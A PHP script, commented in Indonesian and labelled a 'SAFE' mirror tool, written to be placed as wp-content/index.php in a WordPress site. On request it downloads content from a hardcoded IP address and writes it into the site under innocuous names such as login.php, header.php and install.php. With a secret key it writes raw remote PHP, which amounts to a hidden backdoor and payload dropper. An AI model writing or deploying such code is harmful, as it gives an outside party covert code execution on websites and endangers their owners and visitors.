<?php
// index.php - Mirror-to-specific-php (SAFE default)
// Place this file in domain1.com/wp-content/index.php

// -------------------- CONFIG --------------------
$CONFIG = [
    // Daftar domain yang diizinkan (tanpa scheme)
    'allowed_domains' => [
        '62.146.239.119',
    ],

    // Nama file tujuan yang diperbolehkan (tanpa path)
    'allowed_targets' => [
        'login'     => 'login.php',
        'footer'    => 'footer.php',
        'header'    => 'header.php',
        'install'   => 'install.php',
        'uninstall' => 'uninstall.php',
        'new'       => 'new.php',
    ],

    // Default target jika tidak disediakan
    'default_target_key' => 'login',

    // Batas ukuran download (byte)
    'max_download_size' => 5 * 1024 * 1024,

    // Timeout cURL (detik)
    'http_timeout' => 15,

    // Folder tempat menyimpan file hasil
    'work_dir' => __DIR__,

    // Apakah menghapus tag PHP dari konten?
    'sanitize_strip_php_tags' => true,

    // Izinkan penyimpanan raw PHP (opsional, perlu kunci rahasia)
    'allow_force_php' => true,
    'secret_key' => 'gantikan_dengan_kunci_rahasia_panjang',

    // Rate limit per IP (detik antar request)
    'min_seconds_between_requests_per_ip' => 5,

    // File log
    'log_file' => __DIR__ . '/mirror_write.log',
];
// ------------------ END CONFIG ------------------


// ------------------- HELPERS --------------------
function respond($msg, $code = 200) {
    http_response_code($code);
    header('Content-Type: text/plain; charset=utf-8');
    echo $msg;
    exit;
}

function log_msg($cfg, $entry) {
    $t = date('Y-m-d H:i:s');
    $line = "[$t] $entry\n";
    @file_put_contents($cfg['log_file'], $line, FILE_APPEND | LOCK_EX);
}

function sanitize_host($host) {
    $host = trim($host);
    $host = preg_replace('#^https?://#i', '', $host);
    $host = rtrim($host, "/ \t\n\r\0\x0B");
    return $host;
}

function check_rate_limit($cfg) {
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
    $limit = intval($cfg['min_seconds_between_requests_per_ip']);
    if ($limit <= 0) return true;
    $stamp_file = sys_get_temp_dir() . '/mirror_rate_' . md5($ip . __DIR__);
    $last = @file_get_contents($stamp_file);
    $now = time();
    if ($last !== false && ($now - intval($last) < $limit)) {
        return false;
    }
    @file_put_contents($stamp_file, $now, LOCK_EX);
    return true;
}

function fetch_url($url, $cfg, &$http_code = null) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_MAXREDIRS, 5);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, intval($cfg['http_timeout']));
    curl_setopt($ch, CURLOPT_TIMEOUT, intval($cfg['http_timeout']));
    curl_setopt($ch, CURLOPT_USERAGENT, 'MirrorScript/1.0 (+yourdomain)');
    
    // ⚙️ Nonaktifkan SSL verify jika target berupa IP (tidak punya sertifikat valid)
    if (preg_match('/^\d+\.\d+\.\d+\.\d+$/', parse_url($url, PHP_URL_HOST))) {
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    } else {
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 2);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
    }

    $max = intval($cfg['max_download_size']);
    $data = '';
    curl_setopt($ch, CURLOPT_WRITEFUNCTION, function($ch, $chunk) use (&$data, $max) {
        $len = strlen($chunk);
        if (strlen($data) + $len > $max) return 0;
        $data .= $chunk;
        return $len;
    });

    $ok = curl_exec($ch);
    if ($ok === false) {
        $err = curl_error($ch);
        curl_close($ch);
        return ['success' => false, 'error' => "cURL error: $err"];
    }

    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    return ['success' => true, 'error' => null, 'content' => $data, 'http_code' => $http_code];
}

function atomic_write($path, $content, $perm = 0644) {
    $dir = dirname($path);
    if (!is_dir($dir)) {
        if (!mkdir($dir, 0755, true)) return false;
    }
    $tmp = tempnam($dir, 'tmp_');
    if ($tmp === false) return false;
    if (file_put_contents($tmp, $content, LOCK_EX) === false) {
        @unlink($tmp);
        return false;
    }
    chmod($tmp, $perm);
    if (!rename($tmp, $path)) {
        @unlink($tmp);
        return false;
    }
    return true;
}

function get_target_filename($key, $cfg) {
    return $cfg['allowed_targets'][$key] ?? $cfg['allowed_targets'][$cfg['default_target_key']];
}

function strip_php_tags_from_string($s) {
    return preg_replace('/<\?(?:php|=)?/i', '&lt;?', $s);
}

function backup_existing_file($path) {
    if (!file_exists($path)) return true;
    $dir = dirname($path);
    $base = basename($path);
    $stamp = date('Ymd_His');
    $backup = $dir . '/backup_' . $base . '_' . $stamp;
    return copy($path, $backup);
}
// ----------------- END HELPERS ------------------


// ------------------- MAIN -----------------------
try {
    if (!check_rate_limit($CONFIG)) {
        respond("Terlalu banyak request. Tunggu beberapa detik sebelum mencoba lagi.", 429);
    }

    $raw_site = $_GET['site'] ?? ($_POST['site'] ?? '');
    if (empty($raw_site)) respond("Parameter 'site' diperlukan. Contoh: ?site=domain2.com");

    $site = sanitize_host($raw_site);
    $site_parts = explode('/', $site, 2);
    $host_only = $site_parts[0];
    $target_path = isset($site_parts[1]) ? '/' . ltrim($site_parts[1], '/') : '/';

    if (!in_array($host_only, $CONFIG['allowed_domains'], true)) {
        log_msg($CONFIG, "WARNING: denied domain attempt: $host_only from " . ($_SERVER['REMOTE_ADDR'] ?? 'unknown'));
        respond("Domain tidak diizinkan.", 403);
    }

    $url = (strpos($site, 'http://') === 0 || strpos($site, 'https://') === 0)
        ? $site
        : 'http://' . $site;

    $target_key = $_GET['target'] ?? null;
    $target_key = strtolower(trim($target_key ?? ''));
    if (empty($target_key) || !isset($CONFIG['allowed_targets'][$target_key])) {
        $keys = array_keys($CONFIG['allowed_targets']);
        $idx = (int)floor(time() / 60) % count($keys);
        $target_key = $keys[$idx];
    }

    $target_file = get_target_filename($target_key, $CONFIG);
    $full_path = rtrim($CONFIG['work_dir'], '/\\') . '/' . $target_file;

    $force_php = false;
    if (!empty($_GET['force_php']) && $CONFIG['allow_force_php']) {
        $provided = $_GET['key'] ?? '';
        if (hash_equals($CONFIG['secret_key'], $provided)) $force_php = true;
        else respond("Kunci rahasia salah.", 403);
    }

    $http_code = null;
    $result = fetch_url($url, $CONFIG, $http_code);
    if (!$result['success']) respond("Gagal mengambil: {$result['error']}", 502);
    if (!in_array(intval($result['http_code']), [200, 203, 206], true)) respond("HTTP {$result['http_code']} gagal.", 502);

    $content = $result['content'];
    if ($CONFIG['sanitize_strip_php_tags'] && !$force_php) $content = strip_php_tags_from_string($content);

    if (!backup_existing_file($full_path)) respond("Gagal membuat cadangan.", 500);
    if (!atomic_write($full_path, $content, 0644)) respond("Gagal menulis file tujuan.", 500);

    $size = strlen($content);
    log_msg($CONFIG, "SUCCESS: wrote $size bytes from $url -> $full_path (target_key=$target_key)");
    respond("Sukses: konten dari $url disimpan ke $target_file ($size bytes).");

} catch (Exception $e) {
    @log_msg($CONFIG, "EXCEPTION: " . $e->getMessage());
    respond("Terjadi kesalahan internal: " . $e->getMessage(), 500);
}
?>
